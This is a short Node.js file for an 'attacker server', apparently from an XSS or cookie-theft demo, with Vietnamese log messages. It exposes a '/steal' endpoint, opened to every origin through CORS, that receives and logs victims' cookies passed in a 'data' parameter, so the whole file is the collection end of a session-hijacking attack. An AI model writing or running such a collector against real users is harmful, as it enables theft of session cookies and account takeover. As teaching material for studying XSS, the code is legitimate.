const http = require('http');

const PORT = 9999;

const server = http.createServer((req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  const parsedUrl = new URL(req.url, `http://localhost:${PORT}`);

  if (parsedUrl.pathname === '/steal') {
    const data = parsedUrl.searchParams.get('data');
    const timestamp = new Date().toISOString();

    if (data) {
      console.log(`[!] [${timestamp}] ĐÃ ĐÁNH CẮP COOKIE NẠN NHÂN: ${data}`);
    } else {
      console.log(`[!] [${timestamp}] Nhận được request tới /steal nhưng không có tham số data.`);
    }

    res.writeHead(200, { 'Content-Type': 'text/plain; charset=utf-8' });
    res.end('OK');
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' });
  res.end('Not Found');
});

server.listen(PORT, () => {
  console.log(`[Attacker Server] Đang lắng nghe tại http://localhost:${PORT}/steal?data=...`);
});
